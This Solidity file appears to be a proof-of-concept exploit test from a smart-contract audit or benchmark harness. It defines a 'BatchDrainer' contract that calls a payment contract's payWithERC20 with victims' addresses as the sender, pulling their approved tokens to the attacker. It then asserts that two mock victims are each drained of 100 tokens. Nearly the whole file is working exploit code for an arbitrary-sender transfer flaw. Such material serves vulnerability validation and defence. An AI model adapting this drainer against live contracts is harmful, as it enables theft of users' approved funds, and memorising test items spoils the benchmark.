// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IBlueprintPayment_277_L10_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract BatchDrainer_277_L10_r1 {
    function drain(address blueprint, address token, address[] calldata victims, uint256 amount) external {
        for (uint256 i = 0; i < victims.length; i++) {
            IBlueprintPayment_277_L10_r1(blueprint).payWithERC20(token, amount, victims[i], address(this));
        }
    }
}

contract Exploit_277_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address v1 = address(0xB0B1);
        address v2 = address(0xB0B2);
        address attackerEOA = address(0xA77A);
        BatchDrainer_277_L10_r1 drainer = new BatchDrainer_277_L10_r1();

        _victim(v1);
        _victim(v2);
        _attacker(address(drainer));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 amount = 100e18;
        mockToken.mint(v1, 1000e18);
        mockToken.mint(v2, 1000e18);

        vm.prank(v1);
        mockToken.approve(address(blueprint), amount);
        vm.prank(v2);
        mockToken.approve(address(blueprint), amount);

        address[] memory victims = new address[](2);
        victims[0] = v1;
        victims[1] = v2;

        vm.prank(attackerEOA);
        drainer.drain(address(blueprint), address(mockToken), victims, amount);

        assertEq(mockToken.balanceOf(address(drainer)), 2 * amount, "drain failed");
        assertEq(mockToken.balanceOf(v1), 900e18, "victim1 not drained");
        assertEq(mockToken.balanceOf(v2), 900e18, "victim2 not drained");
    }
}
